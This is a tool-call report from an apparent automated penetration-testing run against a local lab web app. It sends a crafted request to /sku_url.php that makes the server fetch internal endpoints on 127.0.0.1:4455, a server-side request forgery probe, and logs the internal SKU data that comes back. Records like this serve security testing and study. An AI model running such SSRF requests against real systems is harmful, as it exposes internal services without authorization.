# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-4
- **Identifier**: ssrf_4455_doc_endpoints
- **Call ID**: 3JWbg5SpHeNaxfUEjMKrxCK9WIn

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 3
delay-seconds: 0
https: auto
max-body-size: 8192
method: GET
packet: |-
    POST /sku_url.php HTTP/1.1
    Host: 127.0.0.1:8081
    User-Agent: Mozilla/5.0
    Content-Type: application/x-www-form-urlencoded
    Accept: */*

    url={{PATH}}
paths: |-
    http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer
    http%3A%2F%2F127.0.0.1%3A4455%2Fsku_validation
    http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 3
[info] Concurrency: 3, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/3] http%3A%2F%2F127.0.0.1%3A4455%2Fsku_validation -> Status: 200, Size: 691 bytes
[info] [3/3] http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process -> Status: 200, Size: 617 bytes
[info] [1/3] http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer -> Status: 200, Size: 795 bytes
[info] === Batch Request Summary ===
[info] Total: 3, Success: 3, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2142261447.txt
[info] === Batch HTTP Request Results ===
Total Requests: 3
Successful: 3
Filtered: 0
Errors: 0

--- Request #2 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fsku_validation
Status: 200
Size: 691 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:04:40 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 691

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_validation" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"success","data":[{"sku":"VAL123","valid":true},{"sku":"VAL456","valid":false},{"sku":"VAL789","valid":false}]}
        </div>
    

</body>
</html>


--- Request #3 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process
Status: 200
Size: 617 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:04:40 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 617

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_process" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"failure","message":"No data received."}
        </div>
    

</body>
</html>


--- Request #1 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer
Status: 200
Size: 795 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:04:40 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 795

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_transfer" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"success","data":[{"sku":"TRF123","description":"Transferred Item 1","quantity":31},{"sku":"TRF456","description":"Transferred Item 2","quantity":17},{"sku":"TRF789","description":"Transferred Item 3","quantity":13}]}
        </div>
    

</body>
</html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      http%3A%2F%2F127.0.0.1%3A4455%2Fsku_validation     200      691       
[info] 3      http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process        200      617       
[info] 1      http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer       200      795       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
